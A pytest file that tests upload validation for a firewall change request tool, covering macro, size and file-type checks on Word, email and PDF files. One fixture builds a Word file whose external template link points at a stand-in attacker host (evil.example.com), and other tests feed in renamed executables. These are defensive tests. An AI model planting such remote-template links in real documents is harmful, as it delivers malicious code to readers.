"""Unit tests for WP-11 T7 upload magic-byte/size validation and worker email metadata extraction."""
from __future__ import annotations

import email.message
import io
import zipfile
from pathlib import Path

import pytest
from docx import Document

from gai.fcr.email_meta import build_test_msg_bytes, extract_email_metadata
from gai.fcr.upload_check import (
    MAX_EMAIL_BYTES,
    MAX_WORD_BYTES,
    UploadValidationError,
    extract_word_prefill,
    validate_docx_bytes,
    validate_email_bytes,
)

FIXTURES = Path(__file__).resolve().parents[1] / "fixtures"


def _make_docx_bytes(
    *,
    tables: list[list[list[str]]] | None = None,
    with_vba: bool = False,
    with_external_rel: bool = False,
) -> bytes:
    doc = Document()
    doc.add_heading("Firewall Change Request", level=1)
    for tbl in tables or []:
        t = doc.add_table(rows=len(tbl), cols=len(tbl[0]))
        for r_idx, row in enumerate(tbl):
            for c_idx, val in enumerate(row):
                t.cell(r_idx, c_idx).text = val
    buf = io.BytesIO()
    doc.save(buf)
    if not with_vba and not with_external_rel:
        return buf.getvalue()

    raw_buf = io.BytesIO(buf.getvalue())
    out_buf = io.BytesIO()
    with zipfile.ZipFile(raw_buf, "r") as zin, zipfile.ZipFile(out_buf, "w") as zout:
        for item in zin.infolist():
            data = zin.read(item.filename)
            if with_external_rel and item.filename == "word/_rels/document.xml.rels":
                data = (
                    b'<?xml version="1.0" encoding="UTF-8"?>'
                    b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                    b'<Relationship Id="rId99" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                    b'Target="https://evil.example.com/template.dotm" TargetMode="External"/>'
                    b"</Relationships>"
                )
            zout.writestr(item, data)
        if with_vba:
            zout.writestr("word/vbaProject.bin", b"FAKEVBA")
    return out_buf.getvalue()


def _make_pdf_bytes(author: str, title: str, creation_date: str, body_text: str = "") -> bytes:
    # Minimal valid PDF 1.4 with Info dictionary and optional page text.
    stream_data = f"BT /F1 12 Tf 72 720 Td ({body_text}) Tj ET".encode("latin-1")
    objs = [
        b"1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n",
        b"2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n",
        (
            b"3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
            b"/Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >> endobj\n"
        ),
        f"4 0 obj << /Length {len(stream_data)} >> stream\n".encode("ascii")
        + stream_data
        + b"\nendstream endobj\n",
        b"5 0 obj << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >> endobj\n",
        (
            f"6 0 obj << /Author ({author}) /Title ({title}) /CreationDate ({creation_date}) >> endobj\n"
        ).encode("latin-1"),
    ]
    out = bytearray(b"%PDF-1.4\n")
    offsets = [0]
    for obj in objs:
        offsets.append(len(out))
        out.extend(obj)
    xref_pos = len(out)
    out.extend(f"xref\n0 {len(objs) + 1}\n0000000000 65535 f \n".encode("ascii"))
    for off in offsets[1:]:
        out.extend(f"{off:010d} 00000 n \n".encode("ascii"))
    out.extend(
        f"trailer << /Size {len(objs) + 1} /Root 1 0 R /Info 6 0 R >>\nstartxref\n{xref_pos}\n%%EOF\n".encode(
            "ascii"
        )
    )
    return bytes(out)


def test_validate_docx_accepts_sample_and_extracts_prefill(tmp_path: Path) -> None:
    sample = (FIXTURES / "fcr" / "FCR-2001-sample.docx").read_bytes()
    validate_docx_bytes(sample, "FCR-2001-sample.docx")

    custom = _make_docx_bytes(
        tables=[
            [
                ["FCR Number:", "FCR-4040"],
                ["Requester:", "Platform Team"],
                ["Business Justification:", "Enable partner API access"],
                ["Rule Owner:", "Jane Doe (App Owner)"],
                ["Access Needed Until:", "2027-06-30"],
            ],
            [
                ["Source IP", "Destination IP", "Port/Service", "Protocol", "Action", "Rule"],
                ["192.0.2.10", "198.51.100.20", "443", "TCP", "Permit", "Add"],
            ],
        ]
    )
    validate_docx_bytes(custom, "FCR-4040.docx")
    p = tmp_path / "fcr.docx"
    p.write_bytes(custom)
    prefill = extract_word_prefill(p)
    assert prefill.fcr_number == "FCR-4040"
    assert prefill.business_reason == "Enable partner API access"
    assert prefill.rule_owner == "Jane Doe (App Owner)"
    assert prefill.access_until == "2027-06-30"
    assert prefill.flow_count == 1


def test_validate_docx_refuses_macros_external_rels_exe_and_oversize() -> None:
    macro_doc = _make_docx_bytes(with_vba=True)
    with pytest.raises(UploadValidationError, match="macro"):
        validate_docx_bytes(macro_doc, "macro.docx")

    ext_doc = _make_docx_bytes(with_external_rel=True)
    with pytest.raises(UploadValidationError, match="external"):
        validate_docx_bytes(ext_doc, "external.docx")

    exe_bytes = b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00" * 64
    with pytest.raises(UploadValidationError, match=r"Word \.docx"):
        validate_docx_bytes(exe_bytes, "renamed.docx")

    oversized = b"PK\x03\x04" + b"\x00" * (MAX_WORD_BYTES + 1)
    with pytest.raises(UploadValidationError, match="10 MB"):
        validate_docx_bytes(oversized, "huge.docx")


def test_validate_email_magic_bytes_and_size_refusals() -> None:
    eml = b"From: hod@example.com\r\nSubject: Approved FCR\r\nDate: Mon, 30 Nov 2026 10:00:00 +0000\r\n\r\nApproved.\r\n"
    assert validate_email_bytes(eml, "approval.eml") == "message/rfc822"

    msg = build_test_msg_bytes(
        sender="infosec@example.com",
        subject="RE: Approval FCR-2001",
        date_rfc2822="Mon, 30 Nov 2026 11:00:00 +0000",
    )
    assert validate_email_bytes(msg, "approval.msg") == "application/vnd.ms-outlook"

    pdf = _make_pdf_bytes("hod@example.com", "Approval Thread", "D:20261130110000Z")
    assert validate_email_bytes(pdf, "approval.pdf") == "application/pdf"

    exe_bytes = b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00" * 128
    with pytest.raises(UploadValidationError, match="executable"):
        validate_email_bytes(exe_bytes, "renamed.pdf")

    elf_bytes = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 64
    with pytest.raises(UploadValidationError, match="executable"):
        validate_email_bytes(elf_bytes, "renamed.eml")

    oversized = b"%PDF-1.4\n" + b"0" * MAX_EMAIL_BYTES
    with pytest.raises(UploadValidationError, match="25 MB"):
        validate_email_bytes(oversized, "big.pdf")


def test_extract_email_metadata_for_eml_msg_and_pdf(tmp_path: Path) -> None:
    msg_obj = email.message.EmailMessage()
    msg_obj["From"] = "HOD Security <hod@example.com>"
    msg_obj["Subject"] = "Approved: Partner Portal Access"
    msg_obj["Date"] = "Mon, 30 Nov 2026 09:15:00 +0000"
    msg_obj.set_content("Approved for deployment.")
    eml_path = tmp_path / "approval.eml"
    eml_path.write_bytes(msg_obj.as_bytes())

    meta_eml = extract_email_metadata(eml_path, "message/rfc822")
    assert meta_eml.sender == "HOD Security <hod@example.com>"
    assert meta_eml.subject == "Approved: Partner Portal Access"
    assert meta_eml.sent_at is not None and "2026" in meta_eml.sent_at

    msg_bytes = build_test_msg_bytes(
        sender="infosec@example.com",
        subject="InfoSec Sign-off FCR-2001",
        date_rfc2822="Mon, 30 Nov 2026 10:30:00 +0000",
    )
    msg_path = tmp_path / "approval.msg"
    msg_path.write_bytes(msg_bytes)

    meta_msg = extract_email_metadata(msg_path, "application/vnd.ms-outlook")
    assert meta_msg.sender is not None and "infosec@example.com" in meta_msg.sender
    assert meta_msg.subject == "InfoSec Sign-off FCR-2001"
    assert meta_msg.sent_at is not None and "2026" in meta_msg.sent_at

    pdf_bytes = _make_pdf_bytes(
        "ciso@example.com",
        "Approved Firewall CR",
        "D:20261130120000Z",
        body_text="Approved by InfoSec",
    )
    pdf_path = tmp_path / "approval.pdf"
    pdf_path.write_bytes(pdf_bytes)

    meta_pdf = extract_email_metadata(pdf_path, "application/pdf")
    assert meta_pdf.sender == "ciso@example.com"
    assert meta_pdf.subject == "Approved Firewall CR"
    assert meta_pdf.sent_at is not None and "2026-11-30" in meta_pdf.sent_at
